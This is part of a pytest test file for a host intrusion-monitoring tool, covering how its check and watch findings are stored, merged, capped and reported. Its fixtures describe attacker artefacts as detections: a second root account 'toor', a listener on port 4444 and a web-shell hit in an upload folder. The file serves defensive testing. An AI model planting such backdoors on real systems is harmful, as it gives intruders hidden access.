    assert "Could not see: the EFI system partition is not mounted" in sr.text(report)
    assert report["verdict"] == "gaps"
    step = next(s for s in report["next_steps"] if "EFI system partition" in s["text"])
    assert step["command"] == "megalodon boot check"


def test_totals_survive_a_result_too_large_to_keep_whole(home, monkeypatch):
    monkeypatch.setattr(results, "MAX_BYTES", 200_000)
    keep("secrets", [dict(rule_id="SECRET_IN_WEB_ROOT", severity="HIGH", path=f"/var/www/{n}", detail="x" * 2200)
                     for n in range(2000)])
    record = results.latest()["secrets"]
    assert record["truncated"] and len(record["result"]["findings"]) < 2000
    assert build()["counts"]["HIGH"] == 2000


# ------------------------------------------------------------------ what a check found, however it says so

def test_suspicious_persistence_entries_are_findings(home):
    # A baseline made before signs were reviewed: the check lists suspicious existing entries and exits 1.
    second_root = dict(category="account", location="toor", technique="T1136.001", severity="CRITICAL",
                       signs=[dict(sign="second_uid_0", line=0)])
    results.keep("persistence", dict(findings=[], suspicious=[second_root], gaps=[]), 1, now=AT)
    report = build()
    persistence = view(report, "persistence")
    assert persistence["findings"][0]["rule_id"] == "PERSISTENCE_SUSPICIOUS"
    assert persistence["findings"][0]["where"] == "toor" and persistence["finding_count"] == 1
    assert report["verdict"] == "act" and report["counts"]["CRITICAL"] == 1


def test_a_check_that_found_something_is_never_nothing_found(home):
    results.keep("rootkit", dict(hidden=["pid 4242"], gaps=[]), 1, now=AT)     # a shape the report cannot list
    rootkit = view(build(), "rootkit")
    assert rootkit["status"] == "findings" and rootkit["findings"][0]["rule_id"] == "CHECK_REPORTED_SOMETHING"
    assert rootkit["findings"][0]["choices"][0]["command"] == "megalodon rootkit check"


def test_a_result_that_cannot_be_opened_is_that_checks_error(home, tmp_path):
    keep("hardening", [])
    folder = Path(results.DEFAULT_FOLDER).expanduser()
    (tmp_path / "elsewhere.json").write_text("{}")
    os.symlink(tmp_path / "elsewhere.json", folder / "boot.json")
    report = build()
    assert view(report, "boot")["status"] == "error" and "cannot be read" in view(report, "boot")["status_text"]
    assert view(report, "hardening")["status"] == "clean", "every other check is still reported"


def test_what_a_live_watch_sees_is_kept_until_accept(home, monkeypatch):
    import argparse
    from megalodon import cli, listener_watch
    kept = cli._watch_keeper(argparse.Namespace(manifest=None), "listeners")
    old = (NOW - timedelta(days=3)).strftime("%Y-%m-%dT%H:%M:%SZ")
    results.add_seen("listeners", dict(rule_id="NEW_LISTENER", severity="HIGH", listener="tcp/0.0.0.0:4444",
                                       programs=[]), now=old)        # seen three days ago, gone since
    listeners = view(build(), "listeners")
    assert listeners["findings"][0]["where"] == "tcp/0.0.0.0:4444" and not listeners.get("stale")
    assert "its watch saw some" in listeners["status_text"]
    cli._watch_keeper(argparse.Namespace(manifest="/other.json"), "listeners")(dict(rule_id="X", severity="HIGH"))
    assert results.seen("listeners")["total"] == 1, "a watch of another baseline keeps nothing"
    kept(dict(rule_id="NEW_LISTENER", severity="HIGH", listener="tcp/0.0.0.0:4444", programs=[]))
    monkeypatch.setattr(listener_watch, "accept", lambda *a, **k: dict(action="accept"))
    assert run_cli(["listeners", "accept"]) == 0
    assert "listeners" not in results.latest(), "reviewed and accepted: no longer to review"


def test_accept_clears_what_the_last_listener_check_found_too(home, monkeypatch):
    # The watch adds to the kept result; under systemd no scheduled check replaces it, so accept must clear it.
    from megalodon import listener_watch
    keep("listeners", [dict(rule_id="NEW_LISTENER", severity="HIGH", listener="tcp/0.0.0.0:22")])
    monkeypatch.setattr(listener_watch, "accept", lambda *a, **k: dict(action="accept"))
    run_cli(["listeners", "accept"])
    assert "listeners" not in results.latest()


def test_the_watch_adds_to_what_the_last_check_found(home):
    keep("listeners", [dict(rule_id="NEW_LISTENER", severity="HIGH", listener="tcp/0.0.0.0:22")])
    _keeper()(_seen(4444))
    assert [f["where"] for f in view(build(), "listeners")["findings"]] == ["tcp/0.0.0.0:22", "tcp/0.0.0.0:4444"]

@pytest.mark.parametrize("check, module, found", [
    ("listeners", "listener_watch", dict(rule_id="NEW_LISTENER", severity="HIGH", listener="tcp/0.0.0.0:4444",
                                         programs=[], techniques=[])),
    ("webroot", "webroot_watch", dict(rule_id="WEB_SHELL_PATTERN", severity="HIGH", path="/var/www/up/x.php",
                                      detail="d", summary="s", techniques=[])),
])
def test_the_watch_commands_keep_what_they_see(home, monkeypatch, check, module, found, capsys):
    import importlib
    watch = importlib.import_module(f"megalodon.{module}")

    class Once:
        def __init__(self, manifest, emit, **kw):
            self.emit = emit

        def run(self, stop, *a, **k):
            self.emit(found)
    monkeypatch.setattr(watch, "Watcher", Once)
    run_cli([check, "watch"])
    assert results.seen(check)["findings"] == [found]


# ------------------------------------------------------------------ what a watch keeps is the saved result, not a copy in memory

def _keeper():
    import argparse
    from megalodon import cli
    return cli._watch_keeper(argparse.Namespace(manifest=None), "listeners")


def _seen(n, severity="HIGH"):
    return dict(rule_id="NEW_LISTENER", severity=severity, listener=f"tcp/0.0.0.0:{n}", programs=[])


def test_a_restarted_watch_keeps_what_it_saw_before(home):
    _keeper()(_seen(1))
    _keeper()(_seen(2))                                   # the watch restarted
    assert [f["where"] for f in view(build(), "listeners")["findings"]] == ["tcp/0.0.0.0:1", "tcp/0.0.0.0:2"]


def test_what_was_accepted_or_checked_since_does_not_come_back(home):
    kept = _keeper()
    kept(_seen(1))
    results.forget("listeners")                           # accept, while the watch runs on
    kept(_seen(2))
    assert [f["where"] for f in view(build(), "listeners")["findings"]] == ["tcp/0.0.0.0:2"]
    keep("listeners", [])                                 # a check, which cannot see what is gone, keeps it
    kept(_seen(3))
    assert [f["where"] for f in view(build(), "listeners")["findings"]] == ["tcp/0.0.0.0:2", "tcp/0.0.0.0:3"]


def test_a_watch_counts_every_finding_beyond_those_it_keeps(home):
    kept = _keeper()
    kept(_seen(0, "HIGH"))
    for n in range(1, results.MAX_FINDINGS + 1):
        kept(_seen(n, "LOW"))
    report = build()
    listeners = view(report, "listeners")
    assert report["counts"]["HIGH"] == 1 and report["counts"]["LOW"] == results.MAX_FINDINGS
    assert listeners["finding_count"] == results.MAX_FINDINGS + 1 and report["verdict"] == "act"
    assert len(results.seen("listeners")["findings"]) == results.MAX_FINDINGS, "the latest are kept"


def test_the_watch_keeps_what_a_check_found_before_its_alert_failed(home):
    results.keep("listeners", dict(findings=[_seen(22)], gaps=[]), 2, now=AT, reason="alerts unavailable")
    _keeper()(_seen(4444))
    assert [f["where"] for f in view(build(), "listeners")["findings"]] == ["tcp/0.0.0.0:22", "tcp/0.0.0.0:4444"]


def test_every_kept_finding_is_listed_read_only(home):
    keep("secrets", [dict(rule_id="SECRET_IN_WEB_ROOT", severity="HIGH", path=f"/var/www/{n}.env") for n in range(40)])
    every = build(every=True)
    assert len(view(every, "secrets")["findings"]) == 40 and view(every, "secrets")["more"] == 0


def test_findings_counted_but_not_kept_are_said_so(home, monkeypatch):
    monkeypatch.setattr(results, "MAX_BYTES", 100_000)
    keep("secrets", [dict(rule_id="SECRET_IN_WEB_ROOT", severity="HIGH", path=f"/srv/{n}" * 3) for n in range(2000)])
    secrets = view(build(every=True), "secrets")
    assert len(secrets["findings"]) == 500 and secrets["not_kept"] == 1500
    assert "…and 1500 more that were counted but not kept" in sr.text(build(every=True))


def test_the_report_command_lists_all_with_all(home, capsys):
    keep("secrets", [dict(rule_id="SECRET_IN_WEB_ROOT", severity="HIGH", path=f"/var/www/{n}.env") for n in range(30)])
    assert run_cli(["report", "--all", "--format", "json"]) == 0
    printed = json.loads(capsys.readouterr().out)
    assert len(view(printed, "secrets")["findings"]) == 30


def test_a_check_keeps_what_the_watch_saw_of_things_since_gone(home, monkeypatch):
    # The watch saw a listener that has since closed; a check cannot see it, and must not erase it.
    from megalodon import listener_watch
    _keeper()(_seen(4444))
    monkeypatch.setattr(listener_watch, "check", lambda *a, **k: dict(findings=[], gaps=[]))
    assert run_cli(["listeners", "check"]) == 0
    listeners = view(build(), "listeners")
    assert [f["where"] for f in listeners["findings"]] == ["tcp/0.0.0.0:4444"]
    monkeypatch.setattr(listener_watch, "check", lambda *a, **k: dict(findings=[_seen(22), _seen(4444)], gaps=[]))
    run_cli(["listeners", "check"])
    listeners = view(build(), "listeners")
    assert [f["where"] for f in listeners["findings"]] == ["tcp/0.0.0.0:22", "tcp/0.0.0.0:4444"], "once each"
    assert listeners["finding_count"] == 2
    monkeypatch.setattr(listener_watch, "accept", lambda *a, **k: dict(action="accept"))
    run_cli(["listeners", "accept"])
    run_cli(["listeners", "check"])
    assert [f["where"] for f in view(build(), "listeners")["findings"]] == ["tcp/0.0.0.0:22", "tcp/0.0.0.0:4444"]


def test_a_check_keeps_the_watch_totals_beyond_those_kept(home, monkeypatch):
    from megalodon import listener_watch
    kept = _keeper()
    kept(_seen(0, "HIGH"))
    for n in range(1, results.MAX_FINDINGS + 1):
        kept(_seen(n, "LOW"))
    monkeypatch.setattr(listener_watch, "check", lambda *a, **k: dict(findings=[], gaps=[]))
    run_cli(["listeners", "check"])
    report = build()
    assert report["counts"]["HIGH"] == 1 and view(report, "listeners")["finding_count"] == results.MAX_FINDINGS + 1


def test_a_finding_the_watch_stamped_is_the_same_finding_a_check_makes(home, monkeypatch):
    # The watch adds when it sent it (and, for the web root, whether it is still there); a check does not.
    from megalodon import listener_watch
    _keeper()(dict(_seen(22), detected_at="2026-11-26T07:00:00Z"))
    monkeypatch.setattr(listener_watch, "check", lambda *a, **k: dict(findings=[_seen(22)], gaps=[]))
    run_cli(["listeners", "check"])
    listeners = view(build(), "listeners")
    assert len(listeners["findings"]) == 1 and listeners["finding_count"] == 1


def test_a_check_that_fails_does_not_erase_what_the_watch_saw(home, monkeypatch):
    from megalodon import listener_watch
    _keeper()(_seen(4444))

    def broken(*a, **k):
        raise listener_watch.ListenerError("the listener baseline cannot be read")
    monkeypatch.setattr(listener_watch, "check", broken)
    assert run_cli(["listeners", "check"]) == 2
    monkeypatch.setattr(listener_watch, "check", lambda *a, **k: dict(findings=[], gaps=[]))
    run_cli(["listeners", "check"])
    assert [f["where"] for f in view(build(), "listeners")["findings"]] == ["tcp/0.0.0.0:4444"]


def test_what_the_watch_saw_is_appended_never_rewritten(home):
    # A check runs while the watch appends: the watch's log is its own file, written by appending one line.
    _keeper()(_seen(1))
    keep("listeners", [])
    _keeper()(_seen(2))
    path = results.seen_path("listeners")
    assert path.stat().st_mode & 0o777 == 0o600 and len(path.read_text().splitlines()) == 2
    assert not (Path(results.DEFAULT_FOLDER).expanduser() / "listeners.json").read_text().count("4444")


def test_the_watches_kept_are_one_list():
    from megalodon import cli
    assert tuple(cli.WATCHES_KEPT) == tuple(results.SEEN_CHECKS)


def test_a_flood_of_watch_findings_is_bounded_and_still_counted(home, monkeypatch):
    # Past half the bound only severities are added (still counted); past the bound nothing (the count says so).
    monkeypatch.setattr(results, "MAX_SEEN_BYTES", 4000)
    monkeypatch.setattr(results, "_SEEN_FULL", 2000)
    kept = _keeper()
    for n in range(200):
        kept(_seen(n, "HIGH" if n == 199 else "LOW"))
    log = results.seen("listeners")
    assert results.seen_path("listeners").stat().st_size < 4000 + 200
    assert all(isinstance(f, dict) and "listener" in f for f in log["findings"])
    assert log["at_least"] and log["total"] < 200 and log["total"] > len(log["findings"])
    listeners = view(build(), "listeners")
    assert listeners["status_text"].startswith("at least ") and listeners["not_kept"] > 0


def test_the_latest_watch_findings_are_the_ones_kept(home):
    kept = _keeper()
    for n in range(results.MAX_FINDINGS + 3):
        kept(_seen(n))
    log = results.seen("listeners")
    assert log["findings"][0]["listener"] == "tcp/0.0.0.0:3" and log["findings"][-1]["listener"].endswith(
        f":{results.MAX_FINDINGS + 2}")


def test_what_the_watch_saw_shows_beside_an_untrusted_check_result(home):
    _keeper()(_seen(4444))
    path = keep("listeners", [])
    os.chmod(path, 0o644)
    listeners = view(build(), "listeners")
    assert listeners["findings"][0]["where"] == "tcp/0.0.0.0:4444" and "cannot be trusted" in listeners["problem"]


def test_a_watch_log_others_could_write_is_not_trusted(home):
    _keeper()(_seen(4444))
    os.chmod(results.seen_path("listeners"), 0o644)
    listeners = view(build(), "listeners")
    assert listeners["findings"] == [] and "cannot be read" in listeners["problem"]
    with pytest.raises(results.ResultError):
        results.add_seen("listeners", _seen(1))


def test_watch_findings_kept_the_earlier_way_are_moved_not_lost(home, monkeypatch):
    # Before the watch's own log, its findings were kept in the check's result, marked seen_by_watch. The first
    # check after the upgrade must not replace them before they are reviewed.
    from megalodon import listener_watch
    results.keep("listeners", dict(findings=[_seen(4444)], gaps=[], seen_by_watch=True), 1, now=AT)
    monkeypatch.setattr(listener_watch, "check", lambda *a, **k: dict(findings=[], gaps=[]))
    run_cli(["listeners", "check"])
    assert [f["where"] for f in view(build(), "listeners")["findings"]] == ["tcp/0.0.0.0:4444"]
    assert results.seen("listeners")["at"] == AT, "kept with when it was seen"


def test_moved_watch_findings_keep_their_counts(home, monkeypatch):
    from megalodon import listener_watch
    path = results.keep("listeners", dict(findings=[_seen(1, "LOW")], gaps=[], seen_by_watch=True), 1, now=AT)
    record = json.loads(path.read_text())
    record.update(findings=3, severities={"HIGH": 1, "LOW": 2}, truncated=True)    # one HIGH no longer kept in full
    path.write_text(json.dumps(record))
    os.chmod(path, 0o600)
    monkeypatch.setattr(listener_watch, "check", lambda *a, **k: dict(findings=[], gaps=[]))
    run_cli(["listeners", "check"])
    report = build()
    assert report["counts"]["HIGH"] == 1 and report["counts"]["LOW"] == 2
    assert view(report, "listeners")["finding_count"] == 3


def test_what_only_a_check_found_goes_when_a_later_check_no_longer_finds_it(home, monkeypatch):
    # A check reports what is there now: its own result is replaced, not moved into the watch's log.
    from megalodon import listener_watch
    monkeypatch.setattr(listener_watch, "check", lambda *a, **k: dict(findings=[_seen(22)], gaps=[]))
    run_cli(["listeners", "check"])
    monkeypatch.setattr(listener_watch, "check", lambda *a, **k: dict(findings=[], gaps=[]))
    run_cli(["listeners", "check"])
    assert view(build(), "listeners")["findings"] == [] and results.seen("listeners") is None


def test_moving_earlier_watch_findings_twice_counts_them_once(home, monkeypatch):
    # A check that moved them and then failed to write its own result is run again: they are not moved twice.
    results.keep("listeners", dict(findings=[_seen(4444)], gaps=[], seen_by_watch=True), 1, now=AT)
    real = results.os.replace

    def fails_once(*a, **k):
        monkeypatch.setattr(results.os, "replace", real)
        raise OSError(28, "No space left on device")
    monkeypatch.setattr(results.os, "replace", fails_once)
    with pytest.raises(OSError):
        results.keep("listeners", dict(findings=[], gaps=[]), 0)
    results.keep("listeners", dict(findings=[], gaps=[]), 0)
    assert results.seen("listeners")["total"] == 1


def test_two_checks_at_once_move_earlier_watch_findings_once(home):
    import threading
    results.keep("listeners", dict(findings=[_seen(4444)], gaps=[], seen_by_watch=True), 1, now=AT)
    start = threading.Barrier(2)

    def check():
        start.wait()
        results.keep("listeners", dict(findings=[], gaps=[]), 0)
    threads = [threading.Thread(target=check) for _ in range(2)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    assert results.seen("listeners")["total"] == 1


def test_results_loads_without_fcntl_and_a_watch_refuses_to_keep_unlocked(home, monkeypatch):
    # Windows has no fcntl: the module must still load, and a watch's result is not kept without the lock.
    import sys
    code = "import sys; sys.modules['fcntl'] = None; import megalodon.results as r; print(r.fcntl)"
    out = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True,
                         cwd=Path(results.__file__).parent.parent)
    assert out.returncode == 0 and out.stdout.strip() == "None", out.stderr
    monkeypatch.setattr(results, "fcntl", None)
    with pytest.raises(results.ResultError, match="file locking"):
        results.keep("listeners", dict(findings=[_seen(4444)], gaps=[]), 1, now=AT)
    assert not (results._folder() / "listeners.json").exists()
    results.keep("devices", dict(findings=[], gaps=[]), 0)            # a check that takes no lock still keeps
    assert (results._folder() / "devices.json").exists()


@pytest.mark.parametrize("kind", ["fifo", "link"])
def test_moving_earlier_watch_findings_opens_the_log_as_safely_as_the_report(home, tmp_path, kind):
    # The move's check for its mark must not follow a link or wait on a pipe, as seen() and the append do not.
    import sys
    results.keep("listeners", dict(findings=[_seen(4444)], gaps=[], seen_by_watch=True), 1, now=AT)
    log = results.seen_path("listeners")
    if kind == "fifo":
        os.mkfifo(log, 0o600)
    else:
        import hashlib    # a link to a file holding the mark of this result: following it would skip the move
        prior = json.loads((results._folder() / "listeners.json").read_text())
        mark = hashlib.sha256(json.dumps(prior, sort_keys=True, default=str).encode()).hexdigest()
        (tmp_path / "elsewhere").write_text(json.dumps(dict(at=AT, moved=mark)) + "\n")
        os.chmod(tmp_path / "elsewhere", 0o600)                         # refused for being a link, not its mode
        log.symlink_to(tmp_path / "elsewhere")
    code = ("import megalodon.results as r\n"
            f"r.DEFAULT_FOLDER = {str(results._folder())!r}\n"
            "try:\n    r.keep('listeners', dict(findings=[], gaps=[]), 0)\n"
            "except OSError as exc:\n    print(type(exc).__name__)\n")
    out = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, timeout=30,
                         cwd=Path(results.__file__).parent.parent, env=dict(os.environ, HOME=str(home)))
    assert out.returncode == 0 and out.stdout.strip() in ("ResultError", "OSError"), (out.stdout, out.stderr)
    assert json.loads((results._folder() / "listeners.json").read_text())["result"]["seen_by_watch"]
    watch = ("import megalodon.results as r\n"
             f"r.DEFAULT_FOLDER = {str(results._folder())!r}\n"
             "try:\n    r.add_seen('listeners', dict(severity='HIGH', listener='tcp/0.0.0.0:1'))\n"
             "except OSError as exc:\n    print(type(exc).__name__)\n")
    out = subprocess.run([sys.executable, "-c", watch], capture_output=True, text=True, timeout=30,
                         cwd=Path(results.__file__).parent.parent)
    assert out.returncode == 0 and out.stdout.strip() in ("ResultError", "OSError"), (out.stdout, out.stderr)


def test_a_finding_after_one_a_full_disk_cut_short_is_still_reported(home, monkeypatch):
    # A full disk writes what fits and raises nothing; the next finding must not be glued to that torn line and
    # skipped with it when the log is read.
    results.add_seen("listeners", _seen(1), now=AT)
    path, real = results.seen_path("listeners"), os.write
    monkeypatch.setattr(os, "write", lambda fd, data: real(fd, bytes(data[:len(data) // 2])))
    with pytest.raises(OSError, match="disk is full"):
        results.add_seen("listeners", _seen(2), now=AT)      # said, so the watch can warn it was not kept
    monkeypatch.setattr(os, "write", real)
    assert not path.read_bytes().endswith(b"\n"), "the second finding was cut short"
    results.add_seen("listeners", _seen(3), now=AT)
    log = results.seen("listeners")
    assert [f["listener"] for f in log["findings"]] == ["tcp/0.0.0.0:1", "tcp/0.0.0.0:3"]
    assert log["total"] == 2
    results.add_seen("listeners", _seen(4), now=AT)
    assert results.seen("listeners")["total"] == 3, "a whole log is appended to as before"


def test_the_watch_log_is_read_only_a_little_past_its_bound(home, monkeypatch):
    results.add_seen("listeners", _seen(1), now=AT)
    line = (json.dumps(dict(at=AT, severity="LOW")) + "\n").encode()
    with open(results.seen_path("listeners"), "ab") as stream:
        stream.write(line * ((3 << 20) // len(line)))                  # 3 MiB of findings
    monkeypatch.setattr(results, "MAX_SEEN_BYTES", 1)
    log = results.seen("listeners")
    assert log["at_least"] and 0 < log["total"] <= ((1 << 20) // len(line)) + 2     # one read of 1 MiB, no more


def test_moved_findings_do_not_push_out_newer_ones(home, monkeypatch):
    from megalodon import listener_watch
    old = (NOW - timedelta(days=1)).strftime("%Y-%m-%dT%H:%M:%SZ")
    results.keep("listeners", dict(findings=[_seen(n, "LOW") for n in range(results.MAX_FINDINGS)], gaps=[],
                                   seen_by_watch=True), 1, now=old)
    results.add_seen("listeners", _seen(9999, "HIGH"), now=AT)       # the upgraded watch, before any check
    monkeypatch.setattr(listener_watch, "check", lambda *a, **k: dict(findings=[], gaps=[]))
    run_cli(["listeners", "check"])
    log = results.seen("listeners")
    assert log["findings"][-1]["listener"] == "tcp/0.0.0.0:9999" and log["at"] == AT
    assert any(f["where"] == "tcp/0.0.0.0:9999" for f in view(build(every=True), "listeners")["findings"])


def test_a_check_only_root_can_run_is_typed_with_sudo(home):
    results.keep("ebpf", dict(error="x"), 2, now=AT,
                 reason="no eBPF baseline at /home/u/.config/megalodon/ebpf.json; run megalodon ebpf baseline")
    report = build()
    assert view(report, "ebpf")["next"] == "sudo megalodon ebpf baseline", "eBPF programs are listed by root only"
    assert view(report, "vulns")["next"] == "megalodon vulns check"
    assert any(s["command"] == "sudo megalodon ebpf baseline" for s in report["next_steps"])


def test_a_search_cut_at_its_limit_is_not_sent_to_run_again(home):
    # Run again, the search is cut at the same limit: the gap is listed under its check, with no step to take.
    keep("hardening", [], gaps=["only part of the file system was searched for file capabilities "
                                "(2000000 files in 9 s)"])
    keep("secrets", [], gaps=["only part of the folders were searched (500000 files in 10 s)"])
    keep("packages", [], gaps=["more than 20000 folders under the homes and application folders: projects and "
                               "virtual environments 4 or more folders down were not all looked for"])
    keep("vulns", [], gaps=["12 processes could not be read; run as root to see every service"])
    report = build()
    texts = [step["text"] for step in report["next_steps"] if "could not look at everything" in step["text"]]
    assert len(texts) == 1 and texts[0].startswith(sr.CHECKS["vulns"]["title"]), texts
    [step] = [s for s in report["next_steps"] if s["text"] == texts[0]]
    assert step["command"] == "sudo megalodon vulns check", "only root sees every process"
    assert view(report, "hardening")["gaps"] and "Could not see: only part of the file system" in sr.text(report)


def test_checks_that_could_not_run_come_before_ones_that_could_not_look_everywhere(home):
    """The next steps are cut at 12: a check that saw nothing outranks one that saw most of what it looks at, and
    the report says how many were left out."""
    ran = [name for name in sr.CHECKS if not sr.CHECKS[name].get("live")]
    failed, partial = ran[0], ran[1:]
    for name in partial:
        keep(name, [], gaps=[f"{name}: a folder could not be read"])
    results.keep(failed, dict(error="no baseline here"), 2, now=AT)
    report = build()
    texts = [step["text"] for step in report["next_steps"]]
    assert any(text.startswith(sr.CHECKS[failed]["title"]) and "could not look" not in text for text in texts), texts
    assert any("have not run yet" in text for text in texts), "the live watches never ran"
    gaps = sum(1 for text in texts if "could not look at everything" in text)
    assert len(texts) == sr.MAX_STEPS and report["more_steps"] == len(partial) - gaps > 0
    assert f"…and {report['more_steps']} more" in sr.text(report) and "more:" in sr.page(report)


def test_an_account_whose_checks_root_runs_is_sent_to_root_s_report(home, tmp_path, monkeypatch, capsys):
    """Root keeps its results in its own home: this account's report would show every check as never run or out of
    date and ask for a second schedule. It names root's report instead, with the command root's units run."""
    from megalodon import guided_review, schedule
    system_units, user_units = tmp_path / "system", tmp_path / "user"
    system_units.mkdir()
    user_units.mkdir()
    monkeypatch.setattr(schedule, "unit_dir", lambda system: system_units if system else user_units)
    keep("persistence", [dict(rule_id="X", severity="HIGH")], at="2026-11-20T08:00:00Z")
    launcher = "/usr/bin/env PYTHONPATH=/opt/megalodon /usr/bin/python3 -s -P -m megalodon"
    for job in ("persistence", "tamper"):
        (system_units / f"megalodon-{job}.service").write_text(
            f"{schedule.MARKER}\n[Service]\nExecStart={launcher} {job} check --alert\n")
    report = build()
    command = f"sudo {launcher} report"
    assert report["verdict"] == "elsewhere" and report["root_schedule"] == dict(jobs=["persistence", "tamper"],
                                                                                command=command)
    assert report["next_steps"] == [dict(text="See the report of root's checks", command=command)]
    shown = sr.text(report)
    assert command in shown and "HIGH" not in shown and "Has not run yet" not in shown, shown
    page = sr.page(report)
    assert sr._e(command) in page and "no findings" not in page and "How you are protected" not in page
    said = []
    assert guided_review.review(report, ask=lambda _: "q", say=said.append) == []
    assert said[-1].endswith(f"sudo {launcher} review")
    (user_units / "megalodon-egress.service").write_text(schedule.MARKER)
    mixed = build()
    assert mixed["root_schedule"] is None, "an account with checks of its own reads its own report"
    assert mixed["account_scope"] == dict(schema="megalodon-account-scope-v1", reported_account="user",
                                         user_view="included", root_view="not_in_report",
                                         system_unit_markers=dict(status="observed", count=2),
                                         system_protection="unverified")
    root_report = sr.build(now=NOW, system=True)
    assert root_report["root_schedule"] is None
    assert root_report["account_scope"]["root_view"] == "included"
    assert root_report["account_scope"]["user_view"] == "not_in_report"


def test_account_scope_never_treats_missing_unit_markers_as_absent_protection(monkeypatch):
    monkeypatch.setattr(sr, "_marked_units", lambda system: [])
    scope = sr._account_scope(False, None)
    assert scope["system_unit_markers"] == dict(status="unknown", count=None)
    assert scope["root_view"] == "not_in_report"
    assert scope["system_protection"] == "unverified"


def test_root_s_report_types_its_commands_as_root_s_units_run_it(home, tmp_path, monkeypatch):
    """Typed by the operator, a bare `megalodon listeners check` runs as the operator, on the operator's results, or
    not at all where root's copy runs from a folder: root's report gives each command as its units run it."""
    from megalodon import schedule
    units = tmp_path / "system"
    units.mkdir()
    monkeypatch.setattr(schedule, "unit_dir", lambda system: units)
    # Run with sudo: `schedule._typed` adds it (its own test covers when).
    monkeypatch.setattr(schedule, "_typed", lambda program, system: f"sudo {program}" if system else program)
    launcher = "/usr/bin/env PYTHONPATH=/opt/megalodon /usr/bin/python3 -s -P -m megalodon"
    (units / "megalodon-persistence.service").write_text(
        f"{schedule.MARKER}\n[Service]\nExecStart={launcher} persistence check --alert\n")
    keep("listeners", [dict(rule_id="NEW_LISTENER", severity="HIGH", subject=f"tcp:{5000 + i}")
                        for i in range(sr.SHOWN_PER_CHECK + 2)])
    report = sr.build(now=NOW, system=True)
    commands = [c["command"] for c in report["next_steps"]]
    for check in report["checks"]:
        commands += [x["command"] for f in check["findings"] for x in f["choices"]]
    commands += [row["fix"] for row in report["setup"] if row.get("fix")]
    assert not [c for c in commands if c.startswith(("megalodon ", "sudo megalodon "))], commands
    assert len([c for c in commands if c.startswith(f"sudo {launcher} ")]) > 5, commands
    assert report["all_findings"] == f"sudo {launcher} report --all"
    assert f"…and 2 more: sudo {launcher} report --all" in sr.text(report)
    view_ = view(report, "listeners")
    assert view_["findings"][0]["choices"][-1]["argv"][0] in ("megalodon", "sudo"), "review resolves argv itself"
    monkeypatch.setattr(schedule, "_typed", lambda program, system: program)
    assert sr.build(now=NOW, system=True)["all_findings"] == f"{launcher} report --all", "root at its own prompt"
    assert build()["all_findings"] == "megalodon report --all", "an account's own report is as before"


def test_a_finding_seen_again_and_again_is_listed_once_with_how_often(home):
    keep("listeners", [dict(rule_id="NEW_LISTENER", severity="MEDIUM", subject="tcp:5193", detail=f"pid {i}")
                       for i in range(7)] + [dict(rule_id="NEW_LISTENER", severity="MEDIUM", subject="tcp:5194")])
    check = view(build(), "listeners")
    shown = [(f["where"], f.get("repeats")) for f in check["findings"]]
    assert shown == [("tcp:5193", 7), ("tcp:5194", None)], shown
    assert check["finding_count"] == 8 and check["severities"]["MEDIUM"] == 8, "every finding still counts"
    text = sr.text(build())
    assert "NEW_LISTENER — tcp:5193 (7 times)" in text and text.count("tcp:5193") == 1
    assert "(7 times)" in sr.page(build())
    assert check["not_kept"] == 0 and check["more"] == 0, "seven kept findings, one line: nothing went unkept"
    assert "counted but not kept" not in text


def test_ages_read_in_the_singular_for_one():
    assert [sr._ago(s) for s in (60, 3600, 5400, 7200, 172800, 59)] == [
        "1 minute", "1 hour", "1 hour", "2 hours", "2 days", "0 minutes"]


def test_jobs_set_up_by_hand_are_not_sent_to_take_baselines(home, monkeypatch):
    """heartbeat and the pushes wait for a monitor's address, the command log for a key kept off the machine:
    `schedule install --take-baselines` sets up neither, so each is given its own command."""
    from megalodon import schedule
    monkeypatch.setattr(schedule, "has_systemd", lambda: True)
    plan = dict(jobs=[dict(job=name, baseline="x") for name in
                      ("persistence", "heartbeat", "timeline-push", "evidence-push", "commands")])
    monkeypatch.setattr(schedule, "plan", lambda **_: plan)
    rows = {row["item"]: row for row in build()["setup"]}
    assert rows["baselines"]["text"] == "1 scheduled job needs a baseline first: persistence"
    assert "take-baselines" in rows["baselines"]["fix"]
    assert rows["job_setup"]["text"].startswith("Not set up yet, so not running: commands — ")
    assert rows["job_setup"]["fix"].startswith("megalodon commands init --key-file ")
    assert rows["heartbeat"]["text"].endswith("heartbeat, timeline-push, evidence-push wait for it, and do not run "
                                              "until it is set up")
    steps = [s["command"] for s in build()["next_steps"]]
    assert any("commands init" in c for c in steps)
    plan["jobs"] = []
    assert {row["item"]: row for row in build()["setup"]}["baselines"]["ok"] is True


def test_a_job_waiting_for_its_baseline_or_setup_is_one_step(home, monkeypatch):
    """Devil's report said `egress learn` twice and named webroot's and the devices' baselines twice: once in the
    row of jobs that wait, and again as each check that could not run. The row says it, once."""
    from megalodon import schedule
    monkeypatch.setattr(schedule, "has_systemd", lambda: True)
    plan = dict(jobs=[dict(job=name, baseline="x") for name in ("webroot", "packages", "egress")])
    monkeypatch.setattr(schedule, "plan", lambda **_: plan)
    results.keep("webroot", None, 2, now=AT, reason="no web-root baseline at /x; run megalodon webroot baseline")
    results.keep("egress", None, 2, now=AT, reason="no egress baseline at /x; run megalodon egress learn")
    results.keep("boot", None, 2, now=AT, reason="the boot log could not be read")
    report = build()
    said = [s["text"] for s in report["next_steps"]]
    assert sum("webroot" in t or "Web server files" in t for t in said) == 1, said
    assert sum("egress" in t or "Programs connecting out" in t for t in said) == 1, said
    assert not any("where software comes from" in t for t in said), "packages is in the row of jobs that wait"
    assert any(t.startswith("How the machine starts: Could not run") for t in said), "a check that broke still is"
    assert "1 check has not run yet" not in " ".join(said) or "checks have not run" not in " ".join(said)
    assert view(report, "webroot")["status"] == "error", "the check itself still says it could not run"


def test_checks_not_run_yet_keep_their_names_as_written(home):
    """"3 checks have not run yet (programs inside the kernel (ebpf), ...)": a title was lowered whole."""
    for check in sr.CHECKS:
        if check != "ebpf":
            keep(check, [])
    said = " ".join(s["text"] for s in build()["next_steps"])
    assert "1 check has not run yet (programs inside the kernel (eBPF))" in said, said


def test_a_check_waiting_for_its_baseline_is_run_by_taking_it(home, monkeypatch):
    """The page said "Unusual logins: Has not run yet. Run it: megalodon logins check", which only says there is no
    baseline and to run `logins learn`."""
    from megalodon import schedule
    monkeypatch.setattr(schedule, "has_systemd", lambda: True)
    plan = dict(jobs=[dict(job=name, baseline="x") for name in ("logins", "webroot", "egress")])
